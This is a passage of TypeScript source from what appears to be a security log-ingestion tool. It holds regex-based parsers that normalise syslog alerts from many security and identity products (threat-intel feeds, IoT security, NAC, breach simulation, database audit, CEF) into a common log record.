  const level: "error" | "warn" | "info" = /critical|high/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "ibm-resilient",
    level,
    category: "security",
    message: `IBM Resilient SOAR: incident=${incidentId ?? "?"} type=${incidentType ?? "?"} [${severity ?? "?"}] status=${status ?? "?"}${owner ? ` owner=${owner}` : ""}`,
    user: safeUser(owner),
    action: status,
    rawLine: line,
    parserUsed: "ibm-resilient",
  };
}

// RSA Archer GRC platform syslog
//   archer: record_id=... application=... field_name=... value=... modified_by=...
export function parseArcherRSA(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/archer|Archer|RSA.*Archer/i.test(line)) return null;
  if (!/record_id=|application=|archer_id=|tracking_id=/i.test(line)) return null;
  const recordId = line.match(/\b(?:record_id|archer_id|tracking_id)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const application = line.match(/\b(?:application|app)[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const fieldName = line.match(/\bfield_name[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const modifiedBy = line.match(/\b(?:modified_by|owner|user)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  // `severity` was read into this variable and then used for NOTHING — not the
  // level, not the message, not a field. So a `critical` Archer finding and a
  // `low` one both arrived as `info` and the grade the record carried was
  // dropped on the way in, with nothing downstream able to recover it.
  return {
    timestamp: new Date(),
    source: "rsa-archer",
    level: severity ? mapSeverity(severity) : "info",
    category: "audit",
    message: `RSA Archer GRC: ${application ?? "?"} record=${recordId ?? "?"}${fieldName ? ` field=${fieldName}` : ""}${modifiedBy ? ` by=${modifiedBy}` : ""}${severity ? ` severity=${severity}` : ""}`,
    user: safeUser(modifiedBy),
    ...(severity ? { fields: { statedSeverity: severity.slice(0, 32) } } : {}),
    rawLine: line,
    parserUsed: "rsa-archer",
  };
}

// Flashpoint threat intelligence syslog alert
//   flashpoint: alert_type=... community=... keyword=... source=... severity=...
export function parseFlashpoint(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/flashpoint|Flashpoint/i.test(line)) return null;
  if (!/alert_type=|community=|flashpoint_id=|source_site=/i.test(line)) return null;
  const alertType = line.match(/\balert_type[=:\s]+([^\s,;<>+"]+)/i)?.[1];
  const community = line.match(/\bcommunity[=:\s]+([^\s,;<>+"]+)/i)?.[1];
  const keyword = line.match(/\bkeyword[=:\s]+([^\s,;<>+"]+)/i)?.[1];
  const sourceSite = line.match(/\bsource_site[=:\s]+([^\s,;<>+"]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /high|critical/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "flashpoint",
    level,
    category: "threat_intel",
    message: `Flashpoint: ${alertType ?? "alert"} [${severity ?? "?"}] community=${community ?? "?"} keyword=${keyword ?? "?"} source=${sourceSite ?? "?"}`,
    action: alertType,
    rawLine: line,
    parserUsed: "flashpoint",
  };
}

// Cybersixgill dark web intelligence syslog alert
//   cybersixgill: alert_name=... actor=... site=... keyword=... severity=... type=...
export function parseCybersixgill(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/cybersixgill|Cybersixgill|sixgill/i.test(line)) return null;
  if (!/alert_name=|actor=|sixgill_id=|site_type=/i.test(line)) return null;
  const alertName = line.match(/\balert_name[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const actor = line.match(/\bactor[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const site = line.match(/\b(?:site|site_type)[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const keyword = line.match(/\bkeyword[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /high|critical/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "cybersixgill",
    level,
    category: "threat_intel",
    message: `Cybersixgill: ${alertName ?? "alert"} [${severity ?? "?"}] actor=${actor ?? "?"} site=${site ?? "?"} keyword=${keyword ?? "?"}`,
    rawLine: line,
    parserUsed: "cybersixgill",
  };
}

// Anomali ThreatStream intelligence platform syslog
//   anomali: intelligence_type=... indicator=... confidence=... severity=... tags=...
export function parseAnomaili(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/anomali|Anomali|threatstream|ThreatStream/i.test(line)) return null;
  if (!/intelligence_type=|indicator=|anomali_id=|tlp=|confidence=/i.test(line)) return null;
  const intelType = line.match(/\bintelligence_type[=:\s]+([^\s,;<>+"]+)/i)?.[1];
  const indicator = line.match(/\bindicator[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const confidence = line.match(/\bconfidence[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const tlp = line.match(/\btlp[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /high|critical/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "anomali",
    level,
    category: "threat_intel",
    message: `Anomali ThreatStream: ${intelType ?? "intel"} indicator=${indicator ?? "?"} confidence=${confidence ?? "?"} [${severity ?? "?"}]${tlp ? ` TLP=${tlp}` : ""}`,
    rawLine: line,
    parserUsed: "anomali",
  };
}

// ThreatQ threat intelligence platform syslog
//   threatq: event_type=... indicator=... score=... status=... source=...
export function parseThreatQ(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/threatq|ThreatQ|threat.*quotient/i.test(line)) return null;
  if (!/event_type=|indicator=|threatq_id=|indicator_type=/i.test(line)) return null;
  const eventType = line.match(/\bevent_type[=:\s]+([^\s,;<>+"]+)/i)?.[1];
  const indicator = line.match(/\bindicator[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const score = line.match(/\bscore[=:\s]+([\d.]+)/i)?.[1];
  const indicatorType = line.match(/\bindicator_type[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const status = line.match(/\bstatus[=:\s]+([^\s,;<>+]+)/i)?.[1];
  const scoreNum = score ? Number(score) : 0;
  const level: "error" | "warn" | "info" = scoreNum >= 8 ? "error" : scoreNum >= 5 ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "threatq",
    level,
    category: "threat_intel",
    message: `ThreatQ: ${eventType ?? "event"} indicator=${indicator ?? "?"} type=${indicatorType ?? "?"} score=${score ?? "?"} status=${status ?? "?"}`,
    rawLine: line,
    parserUsed: "threatq",
  };
}

// ── Batch 31 — IoT/OT Security, NAC, Trellix NX/ETP, Breach Simulation, Mandiant ──

// Armis Asset Intelligence & Security Platform syslog
//   armis: alert_title=... severity=... device_name=... ip=... category=...
export function parseArmisSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\barmis\b|Armis/i.test(line)) return null;
  if (!/alert_title=|device_name=|armis_id=|device_type=/i.test(line)) return null;
  const title = line.match(/\balert_title[=:\s]+([^\s,;<>"]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const deviceName = line.match(/\bdevice_name[=:\s]+([^\s,;<>]+)/i)?.[1];
  const deviceType = line.match(/\bdevice_type[=:\s]+([^\s,;<>]+)/i)?.[1];
  const ipAddr = line.match(/\b(?:ip|device_ip)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const category = line.match(/\bcategory[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /critical|high/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "armis",
    level,
    category: "asset_management",
    message: `Armis: ${title ?? "alert"} [${severity ?? "?"}] device=${deviceName ?? "?"} type=${deviceType ?? "?"}${category ? ` category=${category}` : ""}`,
    sourceIp: safeIp(ipAddr),
    hostname: deviceName,
    rawLine: line,
    parserUsed: "armis",
  };
}

// Asimily Medical IoT Security syslog alert
//   asimily: alert_type=... device=... department=... ip=... cve=... severity=...
export function parseAsimilySyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/asimily|Asimily/i.test(line)) return null;
  if (!/alert_type=|device_category=|asimily_id=|device_class=/i.test(line)) return null;
  const alertType = line.match(/\balert_type[=:\s]+([^\s,;<>]+)/i)?.[1];
  const device = line.match(/\bdevice(?:_name)?[=:\s]+([^\s,;<>]+)/i)?.[1];
  const department = line.match(/\b(?:department|location)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const ipAddr = line.match(/\b(?:ip|device_ip)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const cve = line.match(/\bCVE-[\d-]+/i)?.[0];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /critical|high/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "asimily",
    level,
    category: "asset_management",
    message: `Asimily Medical IoT: ${alertType ?? "alert"} device=${device ?? "?"} [${severity ?? "?"}]${department ? ` dept=${department}` : ""}${cve ? ` ${cve}` : ""}`,
    sourceIp: safeIp(ipAddr),
    hostname: device,
    rawLine: line,
    parserUsed: "asimily",
  };
}

// FortiNAC Network Access Control syslog event
//   fortinac: event_type=... host=... mac=... ip=... user=... action=...
export function parseFortinac(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/fortinac|FortiNAC/i.test(line)) return null;
  if (!/event_type=|mac=|host_name=|fortinac.*id=|nac.*event/i.test(line)) return null;
  const eventType = line.match(/\bevent_type[=:\s]+([^\s,;<>]+)/i)?.[1];
  const host = line.match(/\bhost(?:_name)?[=:\s]+([^\s,;<>]+)/i)?.[1];
  const mac = line.match(/\bmac[=:\s]+([0-9a-fA-F:.-]+)/i)?.[1];
  const ipAddr = line.match(/\b(?:ip|src_ip)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const user = line.match(/\buser[=:\s]+([^\s,;<>]+)/i)?.[1];
  const action = line.match(/\baction[=:\s]+([^\s,;<>]+)/i)?.[1];
  const policy = _kvqLoose(line, "policy");
  const level: "error" | "warn" | "info" = /quarantine|block|deny|isolate/i.test(action ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "fortinac",
    level,
    category: "authentication",
    message: `FortiNAC: ${eventType ?? "event"} host=${host ?? mac ?? "?"} user=${user ?? "?"} action=${action ?? "?"}${policy ? ` policy=${policy}` : ""}`,
    sourceIp: safeIp(ipAddr),
    user: safeUser(user),
    hostname: host,
    action,
    rawLine: line,
    parserUsed: "fortinac",
  };
}

// Trellix Network Security (formerly FireEye NX) IPS/malware syslog
//   trellix-nx: alert_type=... severity=... src_ip=... dst_ip=... malware=... action=...
export function parseTrellixNX(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/trellix.*nx|trellix.*network|FireEye.*NX|fireeye.*network/i.test(line)) return null;
  if (!/alert_type=|malware=|cnc_host=|protocol=|signature=/i.test(line)) return null;
  const alertType = line.match(/\balert_type[=:\s]+([^\s,;<>]+)/i)?.[1];
  const malware = line.match(/\bmalware[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const srcIp = line.match(/\bsrc(?:_ip)?[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const dstIp = line.match(/\bdst(?:_ip)?[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const protocol = line.match(/\bprotocol[=:\s]+([^\s,;<>]+)/i)?.[1];
  const action = line.match(/\baction[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /critical|high/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "trellix-nx",
    level,
    category: "network",
    message: `Trellix NX: ${alertType ?? "alert"} [${severity ?? "?"}] malware=${malware ?? "?"} src=${srcIp ?? "?"} dst=${dstIp ?? "?"} action=${action ?? "?"}`,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    protocol: safeProto(protocol),
    action,
    rawLine: line,
    parserUsed: "trellix-nx",
  };
}

// Trellix Email Threat Prevention (formerly FireEye ETP) syslog
//   trellix-etp: from=... to=... subject=... url=... threat=... action=... sender_ip=...
export function parseTrellixETP(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/trellix.*etp|trellix.*email|FireEye.*ETP|fireeye.*email/i.test(line)) return null;
  if (!/from=|to=|threat=|smtp.*threat|mail.*threat|etp.*alert/i.test(line)) return null;
  const from = line.match(/\bfrom[=:\s]+([^\s,;<>]+)/i)?.[1];
  const to = line.match(/\bto[=:\s]+([^\s,;<>]+)/i)?.[1];
  const threat = line.match(/\bthreat[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const action = line.match(/\baction[=:\s]+([^\s,;<>]+)/i)?.[1];
  const senderIp = line.match(/\b(?:sender_ip|src_ip)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const url = _kvqLoose(line, "url");
  const level: "error" | "warn" | "info" = /malware|phish/i.test(threat ?? "") ? "error" : "warn";
  return {
    timestamp: new Date(),
    source: "trellix-etp",
    level,
    category: "email",
    message: `Trellix ETP: ${threat ?? "threat"} from=${from ?? "?"} to=${to ?? "?"} action=${action ?? "?"}${url ? ` url=${url}` : ""}`,
    sourceIp: safeIp(senderIp),
    user: safeUser(to),
    action,
    rawLine: line,
    parserUsed: "trellix-etp",
  };
}

// AttackIQ Breach & Attack Simulation syslog result
//   attackiq: scenario=... technique=... result=pass|fail test_id=... severity=...
export function parseAttackIQ(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/attackiq|AttackIQ|attack.*simulation|breach.*attack/i.test(line)) return null;
  if (!/scenario=|technique=|test_id=|attackiq_id=|result=/i.test(line)) return null;
  const scenario = line.match(/\bscenario[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const technique = line.match(/\btechnique[=:\s]+([^\s,;<>]+)/i)?.[1];
  const result = line.match(/\bresult[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const testId = line.match(/\b(?:test_id|attackiq_id)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const isFail = /fail|blocked|detected/i.test(result ?? "");
  return {
    timestamp: new Date(),
    source: "attackiq",
    level: isFail ? "warn" : "info",
    category: "security",
    message: `AttackIQ BAS: ${scenario ?? "test"} technique=${technique ?? "?"} result=${result ?? "?"} [${severity ?? "?"}]${testId ? ` id=${testId}` : ""}`,
    action: result,
    rawLine: line,
    parserUsed: "attackiq",
  };
}

// SafeBreach Security Control Validation syslog result
//   safebreach: test_name=... tactic=... attack_vector=... result=blocked|passed|not_blocked
export function parseSafeBreach(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/safebreach|SafeBreach/i.test(line)) return null;
  if (!/test_name=|attack_vector=|safebreach_id=|result=/i.test(line)) return null;
  const testName = line.match(/\btest_name[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const tactic = line.match(/\btactic[=:\s]+([^\s,;<>]+)/i)?.[1];
  const attackVector = line.match(/\battack_vector[=:\s]+([^\s,;<>]+)/i)?.[1];
  const result = line.match(/\bresult[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const isNotBlocked = /not_blocked|passed.*through|undetected/i.test(result ?? "");
  return {
    timestamp: new Date(),
    source: "safebreach",
    level: isNotBlocked ? "error" : "info",
    category: "security",
    message: `SafeBreach: ${testName ?? "test"} tactic=${tactic ?? "?"} vector=${attackVector ?? "?"} result=${result ?? "?"}${isNotBlocked ? " [CONTROL GAP]" : ""}`,
    action: result,
    rawLine: line,
    parserUsed: "safebreach",
  };
}

// Mandiant Advantage / Google Threat Intelligence syslog alert
//   mandiant: alert_type=... indicator=... confidence=... severity=... threat_actor=...
export function parseMandiantSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/mandiant|Mandiant|google.*threat.*intel/i.test(line)) return null;
  if (!/alert_type=|indicator=|threat_actor=|mandiant_id=|confidence=/i.test(line)) return null;
  const alertType = line.match(/\balert_type[=:\s]+([^\s,;<>]+)/i)?.[1];
  const indicator = line.match(/\bindicator[=:\s]+([^\s,;<>]+)/i)?.[1];
  const confidence = line.match(/\bconfidence[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const threatActor = line.match(/\bthreat_actor[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /critical|high/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "mandiant",
    level,
    category: "threat_intel",
    message: `Mandiant: ${alertType ?? "alert"} indicator=${indicator ?? "?"} actor=${threatActor ?? "?"} confidence=${confidence ?? "?"} [${severity ?? "?"}]`,
    action: alertType,
    rawLine: line,
    parserUsed: "mandiant",
  };
}

// ── Batch 30 — Data Governance, IGA, SIEM Platforms, Asset Management ────────

// Varonis DatAdvantage / DatAlert syslog alert
//   varonis: alert_name=... severity=... user=... path=... action=... ip=...
export function parseVaronisSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/varonis|Varonis|DatAlert|DatAdvantage/i.test(line)) return null;
  if (!/alert_name=|alert_id=|varonis.*alert|DatAlert:/i.test(line)) return null;
  const alertName = line.match(/\balert_name[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const user = line.match(/\b(?:by_user|user|username)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const path = _kvqLoose(line, "path", "file_path", "resource");
  const action = line.match(/\baction[=:\s]+([^\s,;<>]+)/i)?.[1];
  const srcIp = line.match(/\b(?:src_ip|ip|source_ip)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /critical|high/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "varonis",
    level,
    category: "data_access",
    message: `Varonis DatAlert: ${alertName ?? "alert"} [${severity ?? "?"}] user=${user ?? "?"} action=${action ?? "?"}${path ? ` path=${path}` : ""}`,
    sourceIp: safeIp(srcIp),
    user: safeUser(user),
    action,
    rawLine: line,
    parserUsed: "varonis",
  };
}

// Netwrix Auditor syslog event
//   netwrix: object_type=... action=... where=... who=... object_name=... what=...
export function parseNetwrixSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/netwrix|Netwrix/i.test(line)) return null;
  if (!/object_type=|action=|who=|object_name=|where=/i.test(line)) return null;
  const objectType = line.match(/\bobject_type[=:\s]+([^\s,;<>]+)/i)?.[1];
  const action = line.match(/\baction[=:\s]+([^\s,;<>]+)/i)?.[1];
  const who = line.match(/\bwho[=:\s]+([^\s,;<>]+)/i)?.[1];
  const where = line.match(/\bwhere[=:\s]+([^\s,;<>]+)/i)?.[1];
  const objectName = line.match(/\bobject_name[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const what = line.match(/\bwhat[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /remove|delete|failed|modified/i.test(action ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "netwrix",
    level,
    category: "audit",
    message: `Netwrix Auditor: ${action ?? "event"} [${objectType ?? "?"}] who=${who ?? "?"} where=${where ?? "?"} object=${objectName ?? "?"}${what ? ` what=${what}` : ""}`,
    user: safeUser(who),
    hostname: where,
    action,
    rawLine: line,
    parserUsed: "netwrix",
  };
}

// IBM z/OS RACF mainframe security audit syslog
//   RACF: IRR... USER=JDOE RACF 0A4 JOB(JDOE123) APPL=CICS ACCESS=READ RESOURCE=FILE.PROD
export function parseIBMRACF(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bRACF\b|ICH70001I|ICH408I|IRR010I|RACF.*VIOLATION|RACF.*ATTEMPT/i.test(line)) return null;
  if (!/\bUSER=|\bRESSOURCE=|\bRESOURCE=|\bACCESS=|RACF/i.test(line)) return null;
  const user = line.match(/\bUSER=([^\s,;<>]+)/i)?.[1];
  const resource = line.match(/\b(?:RESOURCE|RESSOURCE)=([^\s,;<>]+)/i)?.[1];
  const access = line.match(/\bACCESS=([^\s,;<>]+)/i)?.[1];
  const job = line.match(/\bJOB\(([^)]+)\)/)?.[1];
  const appl = line.match(/\bAPPL=([^\s,;<>]+)/i)?.[1];
  const msgId = line.match(/\b(ICH\w+|IRR\w+)\b/)?.[1];
  const isViolation = /VIOLATION|ATTEMPT|DENIED|FAILED/i.test(line);
  return {
    timestamp: new Date(),
    source: "ibm-racf",
    level: isViolation ? "error" : "info",
    category: "authentication",
    message: `IBM RACF${msgId ? ` [${msgId}]` : ""}: user=${user ?? "?"} resource=${resource ?? "?"} access=${access ?? "?"}${job ? ` job=${job}` : ""}${appl ? ` appl=${appl}` : ""}${isViolation ? " [VIOLATION]" : ""}`,
    user: safeUser(user),
    action: access,
    rawLine: line,
    parserUsed: "ibm-racf",
  };
}

// IBM Guardium Database Activity Monitoring syslog policy violation
//   guardium: PolicyViolation: policy=... category=... user=... db=... server=... query_hash=...
export function parseIBMGuardiumSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/guardium|Guardium|IBM.*Guardium/i.test(line)) return null;
  if (!/PolicyViolation|policy_name=|category_name=|server_hostname=|db_user=/i.test(line)) return null;
  const policy = _kvqLoose(line, "policy_name", "PolicyViolation");
  const category = line.match(/\bcategory_name[=:\s]+([^\s,;<>"]+)/i)?.[1];
  const dbUser = line.match(/\bdb_user[=:\s]+([^\s,;<>"]+)/i)?.[1];
  const serverHost = line.match(/\bserver_hostname[=:\s]+([^\s,;<>"]+)/i)?.[1];
  const clientIp = line.match(/\bclient_ip[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>"]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /high|critical/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "ibm-guardium",
    level,
    category: "database",
    message: `IBM Guardium: ${policy ?? "policy violation"} [${category ?? "?"}] user=${dbUser ?? "?"} server=${serverHost ?? "?"}`,
    sourceIp: safeIp(clientIp),
    user: safeUser(dbUser),
    hostname: serverHost,
    rawLine: line,
    parserUsed: "ibm-guardium",
  };
}

// ArcSight CEF (Common Event Format) syslog — generic CEF parser
//   CEF:0|Vendor|Product|Version|SignatureId|Name|Severity| key=value key2=value2 ...
export function parseArcSightCEF(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/^(?:\w+\s+\d+\s+[\d:]+\s+\S+\s+)?CEF:\d+\|/i.test(line)) return null;
  const cefMatch = line.match(/CEF:\d+\|([^|]*)\|([^|]*)\|([^|]*)\|([^|]*)\|([^|]*)\|(\d+)\|(.*)/);
  if (!cefMatch) return null;
  const [, vendor, product, , sigId, eventName, severity, extensions] = cefMatch;
  const ext: Record<string, string> = {};
  extensions.replace(/(\w+)=([^\s]+(?:\s+(?!\w+=)[^\s]+)*)/g, (_, k, v) => { ext[k] = v; return ""; });
  const srcIp = ext.src ?? ext.sourceAddress ?? ext.saddr;
  const dstIp = ext.dst ?? ext.destinationAddress ?? ext.daddr;
  const dstPort = ext.dpt ?? ext.destinationPort;
  const user = ext.suser ?? ext.duser ?? ext.sourceUserName ?? ext.destinationUserName;
  const action = ext.act ?? ext.deviceAction;
  const outcome = ext.outcome ?? ext.Outcome;
  const sev = Number(severity);
  const level: "error" | "warn" | "info" = sev >= 7 ? "error" : sev >= 4 ? "warn" : "info";
  return {
    timestamp: ext.rt ? cefDeviceTime(ext.rt) : new Date(),
    source: `${vendor}/${product}`.toLowerCase().replace(/\s+/g, "-"),
    level,
    category: "security",
    message: `CEF [${vendor}/${product}] ${eventName}${action ? ` action=${action}` : ""}${outcome ? ` outcome=${outcome}` : ""} sig=${sigId}`,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    port: safePort(dstPort ? Number(dstPort) : undefined),
    user: safeUser(user),
    action: action ?? outcome,
    rawLine: line,
    parserUsed: "arcsight-cef",
  };
}

// Silverfort zero trust MFA / risk-based auth syslog
//   silverfort: user=... resource=... protocol=... risk=... action=... reason=...
export function parseSilverfortSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/silverfort|Silverfort/i.test(line)) return null;
  if (!/resource=|risk=|mfa_required=|silverfort_policy=/i.test(line)) return null;
  const user = line.match(/\buser[=:\s]+([^\s,;<>]+)/i)?.[1];
  const resource = _kvqLoose(line, "resource");
  const risk = line.match(/\brisk[=:\s]+([^\s,;<>]+)/i)?.[1];
  const action = line.match(/\baction[=:\s]+([^\s,;<>]+)/i)?.[1];
  const protocol = line.match(/\bprotocol[=:\s]+([^\s,;<>]+)/i)?.[1];
  const reason = line.match(/\breason[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const srcIp = line.match(/\b(?:src_ip|source_ip|ip)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /high|critical/i.test(risk ?? "") ? "error" : /medium/i.test(risk ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "silverfort",
    level,
    category: "authentication",
    message: `Silverfort: ${action ?? "event"} user=${user ?? "?"} resource=${resource ?? "?"} risk=${risk ?? "?"} protocol=${protocol ?? "?"}${reason ? ` reason=${reason}` : ""}`,
    sourceIp: safeIp(srcIp),
    user: safeUser(user),
    action,
    rawLine: line,
    parserUsed: "silverfort",
  };
}

// Saviynt Identity Governance & Administration syslog
//   saviynt: task_type=... endpoint=... status=... username=... access_name=... risk_score=...
export function parseSaviyntSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/saviynt|Saviynt/i.test(line)) return null;
  if (!/task_type=|endpoint=|access_name=|saviynt_id=|certificationid=/i.test(line)) return null;
  const taskType = _kvqLoose(line, "task_type");
  const endpoint = line.match(/\bendpoint[=:\s]+([^\s,;<>]+)/i)?.[1];
  const username = line.match(/\b(?:username|user)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const accessName = line.match(/\baccess_name[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const riskScore = line.match(/\brisk_score[=:\s]+([\d.]+)/i)?.[1];
  const status = line.match(/\bstatus[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = riskScore && Number(riskScore) >= 75 ? "error" : riskScore && Number(riskScore) >= 50 ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "saviynt",
    level,
    category: "identity",
    message: `Saviynt IGA: ${taskType ?? "event"} user=${username ?? "?"} access=${accessName ?? "?"} endpoint=${endpoint ?? "?"} status=${status ?? "?"}${riskScore ? ` risk=${riskScore}` : ""}`,
    user: safeUser(username),
    action: status,
    rawLine: line,
    parserUsed: "saviynt",
  };
}

// Oracle Database Unified Audit syslog (SQL*Plus / Audit Trail)
//   oracle: AUDIT_TYPE=STANDARD DB_USER=SCOTT OS_USER=oracle ACTION=SELECT OBJECT_NAME=EMPLOYEES
export function parseOracleDBAudit(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bORACLE\b|ORA-\d{5}|AUDIT.*ORACLE|db_type=oracle|oracle.*audit/i.test(line)) return null;
  if (!/AUDIT_TYPE=|DB_USER=|OBJECT_NAME=|ACTION_NAME=|ACTION=/i.test(line)) return null;
  const auditType = line.match(/\bAUDIT_TYPE[=:\s]+([^\s,;<>]+)/i)?.[1];
  const dbUser = line.match(/\bDB_USER[=:\s]+([^\s,;<>]+)/i)?.[1];
  const osUser = line.match(/\bOS_USER[=:\s]+([^\s,;<>]+)/i)?.[1];
  const action = line.match(/\b(?:ACTION_NAME|ACTION)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const objectName = line.match(/\bOBJECT_NAME[=:\s]+([^\s,;<>]+)/i)?.[1];
  const returnCode = line.match(/\bRETURN_CODE[=:\s]+(\d+)/i)?.[1];
  const hostName = line.match(/\b(?:DB_HOST|HOSTNAME)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const isFailed = returnCode && returnCode !== "0";
  return {
    timestamp: new Date(),
    source: "oracle-db",
    level: isFailed ? "warn" : "info",
    category: "database",
    message: `Oracle Audit [${auditType ?? "?"}]: ${action ?? "?"} on ${objectName ?? "?"} by ${dbUser ?? "?"}${osUser ? ` (os=${osUser})` : ""}${returnCode ? ` rc=${returnCode}` : ""}`,
    user: safeUser(dbUser),
    hostname: hostName,
    rawLine: line,
    parserUsed: "oracle-db-audit",
  };
}

// ── Batch 29 — Microsoft Products: PowerShell, AMSI, AppLocker, BitLocker, WMI, SCCM, WSUS, RDS ──
//
// Every `computer` read from here to the end of the Windows families falls back
// to `Hostname`. NXLog's im_msvistalog — the most common Windows shipper — emits
